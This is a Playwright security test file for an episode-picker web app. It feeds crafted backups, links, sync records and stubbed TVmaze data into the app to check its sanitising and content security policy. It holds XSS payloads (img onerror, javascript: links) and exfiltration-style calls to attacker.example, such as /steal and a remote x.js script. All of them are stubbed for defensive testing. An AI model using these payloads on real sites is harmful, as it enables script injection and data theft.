// Untrusted data: a crafted backup file, sync link, saved show or sync record must never run script, and the
// content security policy must hold on every address without getting in the way of TVmaze, the sheet or sync.
// Runs its own servers with made-up data and stubs every outside address, so it ignores BASE.
//   node tests/security.test.mjs [chromium|webkit]
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import { execFileSync } from 'node:child_process';
import http from 'node:http';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const pw = createRequire(import.meta.url)('playwright');
const ENGINES = process.argv[2] ? [process.argv[2]] : ['chromium', 'webkit'];
const SYNC = 'https://episode-picker-sync.ajazz16.workers.dev';
const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.svg': 'image/svg+xml', '.png': 'image/png', '.webmanifest': 'application/manifest+json' };
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ep-security-'));
let pass = 0, fail = 0;
const ok = (c, m) => { if (c) pass++; else { fail++; console.log('  FAIL', m); } };

// ---------- three copies of the app ----------
// bare:  the policy taken out of index.html, so only the app's own cleaning stands between bad data and the page
// pages: like GitHub Pages: a sub-folder and no headers, so only the policy inside index.html
// cloud: what `npm run build` makes, with its _headers applied the way Cloudflare does
const dist = path.join(tmp, 'dist');
execFileSync(process.execPath, [path.join(ROOT, 'tools/build-site.mjs'), dist]);
function headerRules(text) {
  const rules = []; let cur = null;
  for (const line of text.split('\n')) {
    if (!line.trim() || line.startsWith('#')) continue;
    if (!/^\s/.test(line)) rules.push(cur = { at: line.trim(), h: {} });
    else { const i = line.indexOf(':'); cur.h[line.slice(0, i).trim()] = line.slice(i + 1).trim(); }
  }
  return p => Object.assign({}, ...rules.filter(r => r.at === p || (r.at.endsWith('*') && p.startsWith(r.at.slice(0, -1)))).map(r => r.h));
}
const cloudHeaders = fs.existsSync(path.join(dist, '_headers')) ? headerRules(fs.readFileSync(path.join(dist, '_headers'), 'utf8')) : () => ({});
const POLICY = /<meta http-equiv="Content-Security-Policy"[^>]*>\n?/;
function serve(root, prefix, headers, edit = t => t) {
  const srv = http.createServer((req, res) => {
    let p = decodeURIComponent(new URL(req.url, 'http://x').pathname);
    if (!p.startsWith(prefix)) { res.writeHead(404); return res.end(); }
    p = '/' + p.slice(prefix.length); if (p === '/') p = '/index.html';
    const f = path.join(root, p);
    if (!f.startsWith(root) || !fs.existsSync(f) || fs.statSync(f).isDirectory()) { res.writeHead(404); return res.end(); }
    const body = p === '/index.html' ? Buffer.from(edit(fs.readFileSync(f, 'utf8'))) : fs.readFileSync(f);
    res.writeHead(200, { 'Content-Type': TYPES[path.extname(f)] || 'application/octet-stream', 'Content-Length': body.length, ...headers(p) });
    res.end(body);
  });
  return new Promise(done => srv.listen(0, '127.0.0.1', () => done({ srv, url: `http://127.0.0.1:${srv.address().port}${prefix}` })));
}
const bare = await serve(ROOT, '/', () => ({}), t => t.replace(POLICY, ''));
const pages = await serve(ROOT, '/episode-picker/', () => ({}));
const cloud = await serve(dist, '/', cloudHeaders);

// ---------- made-up bad data ----------
// Every field carries its own marker, so a failure names the field that got through.
const P = f => `"'><img src=x onerror="(window.__ran=window.__ran||[]).push('${f}')">`;
const JS = "javascript:(window.__ran=window.__ran||[]).push('link')";
const badEp = (over = {}) => ({ s: 1, e: 1, title: 'Pilot ' + P('title'), n: P('n'), year: P('year'), alt: P('alt'), airdate: P('airdate'), writer: P('writer'), director: P('director'), note: P('note'),
  picker: P('picker'), rating: P('rating'), ghosts: P('ghosts'), night: P('night'), tag: P('tag'), via: P('via'), runtime: P('runtime'), tv: P('tv'), link: JS, synopsis: P('synopsis'), synopsisSource: 'wikipedia', synopsisUrl: JS, ...over });
const badShow = (id, eps, over = {}) => ({ slug: P('slug'), name: `Nice Show ${id}`, years: P('years'), network: P('network'), tvmaze: id, color: P('color'), count: P('count'), seasons: P('seasons'),
  source: P('source'), updated: P('updated'), sheet: 'https://attacker.example/sheet.csv', from: 'refused', problem: P('problem'), custom: P('custom'), episodes: eps, ...over });
const BAD = {
  'tvm-1': badShow(1, [badEp(), badEp({ e: 2, airdate: '<b><i><u>', title: 'Second' })]),
  'tvm-2': badShow(2, [badEp({ id: P('id') }), badEp({ e: 2, id: P('id2'), link: undefined })], { kind: 'films', groupBy: 'night', filters: ['night', 'rating', 'decade'] }),
  'tvm-3': badShow(3, [badEp({ id: P('id'), synopsis: undefined })], { kind: 'films' }),
  'tvm-4': badShow(4, [badEp({ synopsis: undefined })]),
  buffy: badShow(5, [badEp(), badEp({ id: P('id') })]), // pretends to be a built-in show
};
const KEYS = Object.keys(BAD);
const badBackup = { app: 'episode-picker', version: 1, exported: '2026-12-01T00:00:00.000Z', state: { shows: { 'tvm-1': { watched: ['1x1'] }, buffy: { watched: ['2x1'] } }, pickFrom: 'all' }, custom: BAD };
const badFile = path.join(tmp, 'crafted.json'); fs.writeFileSync(badFile, JSON.stringify(badBackup));

// A real one, as the app has written them since the first version (fields and their order included)
const goodEps = [1, 2, 3].map(n => ({ n, s: 1, e: n, title: `Fake & Co <${n}>`, alt: '', airdate: `2020-01-0${n}`, writer: '', director: '', runtime: n === 2 ? null : 30, tv: 9000 + n, ...(n === 1 && { synopsis: 'A <quiet> start & more.', synopsisSource: 'tvmaze' }) }));
const GOOD = { 'tvm-999': { slug: 'tvm-999', name: 'Fake "Show" & Co', years: '2020–', network: 'Net', tvmaze: 999, color: '#3d4f9e', count: 3, seasons: 1, source: 'TVmaze', updated: '2026-12-01', episodes: goodEps } };
const goodFile = path.join(tmp, 'good.json');
fs.writeFileSync(goodFile, JSON.stringify({ app: 'episode-picker', version: 1, exported: '2026-12-01T00:00:00.000Z', state: { shows: { 'tvm-999': { watched: ['1x2'], seasons: null, skipWatched: false } }, pickFrom: 'all' }, custom: GOOD }));

const TVMAZE = [{ id: P('tv-id'), season: '1', number: P('tv-number'), name: P('tv-name'), airdate: P('tv-date'), runtime: P('tv-runtime'), type: 'regular' },
  { id: 71, season: 1, number: 2, name: 'Fine', airdate: '2020-01-02', runtime: 30, type: 'regular' }];

async function run(name) {
  console.log(`== ${name}`);
  const browser = await pw[name].launch(name === 'chromium' ? { args: ['--mute-audio'] } : {});
  const outside = new Set();
  // A device. Outside addresses never leave the machine: stubs answer, inside the page (like backup.test.cjs), after
  // the policy has had its say through a real request that Playwright answers.
  async function device(url, saved, { syncRecord, stub = true } = {}) {
    const ctx = await browser.newContext({ viewport: { width: 1100, height: 900 } });
    const errors = [];
    await ctx.route(u => !u.href.startsWith('http://127.0.0.1:'), r => {
      const u = r.request().url(); outside.add(u);
      const cors = { 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Headers': '*', 'Access-Control-Allow-Methods': '*' };
      if (r.request().method() === 'OPTIONS') return r.fulfill({ status: 204, headers: cors });
      if (u.startsWith(SYNC)) return r.fulfill({ headers: cors, json: syncRecord || JSON.parse(r.request().postData() || '{}') });
      if (/api\.tvmaze\.com\/shows\/\d+\/episodes/.test(u)) return r.fulfill({ headers: cors, json: TVMAZE });
      if (/api\.tvmaze\.com\/shows\/\d+$/.test(u)) return r.fulfill({ headers: cors, json: { id: 71, name: 'Stub ' + P('tv-show'), premiered: P('tv-prem'), network: { name: P('tv-net') } } });
      if (/api\.tvmaze\.com\/search/.test(u)) return r.fulfill({ headers: cors, json: [{ show: { id: P('search-id'), name: P('search-name'), genres: [P('genre')] } }] });
      return r.fulfill({ status: 200, headers: cors, body: 'ok' });
    });
    await ctx.addInitScript(s => {
      window.__blocked = [];
      document.addEventListener('securitypolicyviolation', e => window.__blocked.push(`${e.effectiveDirective} ${e.blockedURI}`));
      if (s && location.protocol === 'http:' && !localStorage.getItem('seeded')) { for (const [k, v] of Object.entries(s)) localStorage.setItem(k, JSON.stringify(v)); localStorage.setItem('seeded', '1'); }
    }, saved || null);
    const page = await ctx.newPage();
    page.on('pageerror', e => { if (!/access control checks/.test(e.message)) errors.push(e.message); });
    page.on('dialog', d => d.accept());
    return { ctx, page, errors, url: url + '?nosw' };
  }
  const custom = page => page.evaluate(() => JSON.parse(localStorage.getItem('episode-picker-custom-v1') || '{}'));
  // Is anything in the page that shouldn't be? Bad data may show as text, never as elements, handlers or odd links.
  async function clean(d, where) {
    await d.page.waitForTimeout(120);
    const r = await d.page.evaluate(() => ({
      ran: [...new Set(window.__ran || [])],
      img: document.querySelectorAll('img, iframe, object, embed, body script:not([src]), #view b b, #view u').length,
      on: [...document.querySelectorAll('*')].filter(e => [...e.attributes].some(a => /^on/i.test(a.name))).length,
      links: [...document.querySelectorAll('a[href]')].map(a => a.getAttribute('href')).filter(h => !/^(#|https:\/\/|blob:)/.test(h)),
    }));
    ok(!r.ran.length, `${name} ${where}: script ran from ${r.ran.join(', ')}`);
    ok(!r.img && !r.on, `${name} ${where}: data became elements (${r.img} elements, ${r.on} handlers)`);
    ok(!r.links.length, `${name} ${where}: odd links ${r.links.join(' ').slice(0, 80)}`);
  }
  const go = async (d, hash) => { await d.page.goto('about:blank'); await d.page.goto(d.url + hash); await d.page.waitForFunction(() => { const v = document.querySelector('#view'); return v && !/^(Loading|Reading)/.test(v.textContent.trim()); }); };
  // Look at every screen the shows appear on, and use them
  async function tour(d, where) {
    await go(d, '#/'); await clean(d, `${where}, home`);
    for (const slug of KEYS) {
      await go(d, `#/show/${slug}`);
      await clean(d, `${where}, show ${slug}`);
      for (let i = 0; i < Math.min(2, await d.page.locator('#list .row').count()); i++) {
        await d.page.locator('#list .row .t').nth(i).click({ timeout: 3000 }).catch(() => {});
        await clean(d, `${where}, ticket ${slug} ${i}`);
      }
      if (await d.page.locator('#search').count()) { await d.page.fill('#search', 'pilot'); await clean(d, `${where}, search ${slug}`); }
    }
    await go(d, '#/order/buffy-angel'); await clean(d, `${where}, watch order`);
    await go(d, '#/backup'); await clean(d, `${where}, backup screen`);
  }
  // What ends up saved: only known fields, right types
  const EP = ['n', 's', 'e', 'title', 'alt', 'airdate', 'writer', 'director', 'runtime', 'tv', 'synopsis', 'synopsisSource'];
  const SHOW = ['slug', 'name', 'years', 'network', 'tvmaze', 'color', 'count', 'seasons', 'source', 'updated', 'episodes'];
  function tidy(c, where) {
    const odd = [];
    for (const [slug, s] of Object.entries(c)) {
      odd.push(...Object.keys(s).filter(k => !SHOW.includes(k)));
      if (s.slug !== slug || !Number.isInteger(s.count) || (s.color !== undefined && !/^#[0-9a-f]{6}$/i.test(s.color))) odd.push(slug);
      for (const e of s.episodes || []) {
        odd.push(...Object.keys(e).filter(k => !EP.includes(k)));
        for (const k of ['n', 's', 'e', 'runtime', 'tv']) if (e[k] != null && !Number.isInteger(e[k])) odd.push(k);
        if (e.airdate && !/^\d{4}-\d\d-\d\d$/.test(e.airdate)) odd.push('airdate');
      }
    }
    ok(!odd.length, `${name} ${where}: saved odd fields ${[...new Set(odd)].join(', ')}`);
  }
  const jobs = [];
  const job = (title, fn) => jobs.push(fn().catch(e => ok(false, `${name} ${title}: ${e.message.split('\n')[0]}`)));

  // ---------- 1. crafted file, 2. crafted link: Merge, then look everywhere ----------
  job('file', async () => {
    const d = await device(bare.url);
    await go(d, '#/backup');
    await d.page.setInputFiles('#importFile', badFile);
    await d.page.waitForSelector('#mergeBtn'); await clean(d, 'file, confirm screen');
    await d.page.click('#mergeBtn'); await d.page.waitForFunction(() => location.hash === '#/');
    await clean(d, 'file, after Merge');
    const c = await custom(d.page); tidy(c, 'file');
    ok(c['tvm-1'] && c['tvm-1'].episodes.length === 2, `${name} file: the show itself still arrives`);
    await tour(d, 'file');
    ok(!d.errors.length, `${name} file: page errors ${d.errors.join(' | ')}`);
    await go(d, '#/show/tvm-1');
    ok(await d.page.locator('#list .row').count() === 2 && await d.page.locator('#list .row.watched').count() === 1, `${name} file: cleaned show lists its episodes and marks`);
    await go(d, '#/show/buffy');
    ok(await d.page.locator('#list .row').count() === 144, `${name} file: an added show can't stand in for a built-in one`);
    await d.ctx.close();
  });
  job('link', async () => {
    const d = await device(bare.url);
    await go(d, '#/backup');
    const code = await d.page.evaluate(b => window.EPBackup.toCode(b), badBackup);
    await go(d, `#/import/${code}`);
    await d.page.waitForSelector('#mergeBtn'); await clean(d, 'link, confirm screen');
    await d.page.click('#mergeBtn'); await d.page.waitForFunction(() => location.hash === '#/');
    tidy(await custom(d.page), 'link');
    await tour(d, 'link');
    await d.ctx.close();
  });
  // ---------- 3. a show saved by an earlier version ----------
  job('saved', async () => {
    const saved = { ...BAD, ...GOOD, 'tvm-6': { slug: 'tvm-6', name: 'No list', tvmaze: 6 }, 'tvm-7': 'not a show' };
    const d = await device(bare.url, { 'episode-picker-custom-v1': saved, 'episode-picker-v2': { shows: { 'tvm-999': { watched: ['1x2'], seasons: null, skipWatched: false } }, pickFrom: 'all' } });
    await tour(d, 'saved');
    const c = await custom(d.page); tidy(c, 'saved');
    ok(JSON.stringify(c['tvm-999']) === JSON.stringify(GOOD['tvm-999']), `${name} saved: an honest show is left exactly as it was`);
    ok(!d.errors.length, `${name} saved: page errors ${d.errors.join(' | ')}`);
    await go(d, '#/show/tvm-999');
    ok(await d.page.locator('#list .row').count() === 3 && await d.page.locator('#list .row.watched').count() === 1, `${name} saved: honest show works`);
    await d.ctx.close();
  });
  // ---------- 4. TVmaze and the sync server are checked too ----------
  job('sync', async () => {
    const rec = { app: 'episode-picker', version: 2, exported: '2026-12-01T00:00:00.000Z', state: { shows: { 'tvm-71': { watched: ['1x2'] } }, pickFrom: 'all' },
      custom: { 'tvm-71': { tvmaze: 71, name: { a: P('sync-name') }, color: 'red;background:url(https://attacker.example/c)' }, [P('sync-slug')]: { tvmaze: 72, name: 'x', color: '#112233' } }, sync: {} };
    const d = await device(bare.url, { 'episode-picker-sync-v1': { code: 'A'.repeat(22), saved: true, sync: {}, seen: null, last: null } }, { syncRecord: rec });
    await go(d, '#/');
    await d.page.waitForFunction(() => 'tvm-71' in JSON.parse(localStorage.getItem('episode-picker-custom-v1') || '{}'), null, { timeout: 8000 });
    const c = await custom(d.page); tidy(c, 'sync');
    ok(Object.keys(c).length === 1, `${name} sync: only well-formed shows are taken`);
    ok(typeof c['tvm-71'].name === 'string' && /^#/.test(c['tvm-71'].color), `${name} sync: name and colour checked`);
    await clean(d, 'sync, home');
    await go(d, '#/show/tvm-71'); await clean(d, 'sync, show');
    ok(await d.page.locator('#list .row').count() === 1, `${name} sync: TVmaze episodes without real numbers are left out`);
    await go(d, '#/add'); await d.page.fill('#showSearch', 'anything'); await d.page.waitForSelector('.result'); await clean(d, 'add a show');
    await d.ctx.close();
  });
  // ---------- 5. a real backup still imports, unchanged ----------
  job('good', async () => {
    const d = await device(pages.url);
    await go(d, '#/backup');
    await d.page.setInputFiles('#importFile', goodFile);
    await d.page.waitForSelector('#mergeBtn'); await d.page.click('#mergeBtn'); await d.page.waitForFunction(() => location.hash === '#/');
    ok(JSON.stringify(await custom(d.page)) === JSON.stringify(GOOD), `${name} good: a real backup's shows arrive byte for byte`);
    await go(d, '#/show/tvm-999/1x1');
    ok(await d.page.textContent('[data-title]') === 'Fake & Co <1>', `${name} good: titles with & and < read right`);
    ok(await d.page.getAttribute('[data-credit] a', 'href') === 'https://www.tvmaze.com/episodes/9001', `${name} good: TVmaze credit link`);
    await d.ctx.close();
  });
  // ---------- 6. the policy, on both kinds of address ----------
  for (const [kind, site] of [['pages', pages], ['cloud', cloud]]) job(kind, async () => {
    const d = await device(site.url);
    for (const h of ['#/', '#/show/bobs-burgers/1x1', '#/show/ghibli', '#/show/halloweenies', '#/order/buffy-angel', '#/add', '#/backup']) await go(d, h);
    await d.page.waitForSelector('#qr svg');
    ok(!(await d.page.evaluate(() => window.__blocked)).length, `${name} ${kind}: the app's own screens trip nothing: ${await d.page.evaluate(() => window.__blocked.join(' | '))}`);
    ok(await d.page.evaluate(() => { const e = document.createElement('i'); e.setAttribute('style', 'color:red'); return getComputedStyle(document.body.appendChild(e)).color === 'rgb(255, 0, 0)'; }), `${name} ${kind}: inline colours still apply`);
    const r = await d.page.evaluate(async sync => {
      const reach = u => fetch(u).then(x => x.ok, () => false);
      const out = { yes: {}, no: {} };
      for (const u of ['https://api.tvmaze.com/shows/71', 'https://docs.google.com/spreadsheets/d/e/x/pub?output=csv', 'https://doc-0k-sheets.googleusercontent.com/pub/x', `${sync}/v1/s/${'A'.repeat(22)}`]) out.yes[u] = await reach(u);
      for (const u of ['https://attacker.example/steal', 'https://api.tvmaze.com.attacker.example/']) out.no[u] = await reach(u);
      document.querySelector('#view').insertAdjacentHTML('beforeend', '<img src="x" onerror="window.__ran=[1]"><a id="jsl" href="javascript:window.__ran=[2]">x</a>');
      document.querySelector('#jsl').click();
      const s = document.createElement('script'); s.textContent = 'window.__ran=[3]'; document.body.append(s);
      const x = document.createElement('script'); x.src = 'https://attacker.example/x.js'; document.body.append(x);
      const b = document.createElement('base'); b.href = 'https://attacker.example/'; document.head.append(b);
      await new Promise(f => setTimeout(f, 400));
      return { ...out, ran: window.__ran || null, base: document.baseURI };
    }, SYNC);
    ok(Object.values(r.yes).every(Boolean), `${name} ${kind}: TVmaze, the sheet and sync are reachable ${JSON.stringify(r.yes)}`);
    ok(!Object.values(r.no).some(Boolean), `${name} ${kind}: nowhere else is ${JSON.stringify(r.no)}`);
    ok(!r.ran, `${name} ${kind}: injected script doesn't run (${r.ran})`);
    ok(!r.base.includes('attacker'), `${name} ${kind}: the page's base can't be moved`);
    await d.ctx.close();
  });
  await Promise.all(jobs);
  ok(![...outside].some(u => /attacker/.test(u)), `${name}: nothing was sent to the attacker's address ${[...outside].filter(u => /attacker/.test(u)).join(' ')}`);
  await browser.close();
}

// ---------- 7. headers from the build ----------
{
  const h = cloudHeaders('/'), idx = cloudHeaders('/index.html'), sw = cloudHeaders('/sw.js');
  const meta = (/http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(fs.readFileSync(path.join(ROOT, 'index.html'), 'utf8')) || [])[1];
  ok(meta && !/unsafe-inline|unsafe-eval|\*(?!\.googleusercontent)/.test((/script-src ([^;]+)/.exec(meta) || [])[1]), 'index.html has a policy with no inline script');
  ok(h['Content-Security-Policy'] === `${meta}; frame-ancestors 'none'`, 'header policy is the page policy plus frame-ancestors');
  ok(h['X-Content-Type-Options'] === 'nosniff' && h['Referrer-Policy'] === 'no-referrer' && h['X-Frame-Options'] === 'DENY' && /geolocation=\(\)/.test(h['Permissions-Policy'] || ''), 'same headers as Family Recipes');
  ok(idx['Cache-Control'] === 'no-cache' && sw['Cache-Control'] === 'no-cache', 'the cache rules are still there');
}
await Promise.all(ENGINES.map(run));
for (const s of [bare, pages, cloud]) s.srv.close();
fs.rmSync(tmp, { recursive: true, force: true });
console.log(`${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
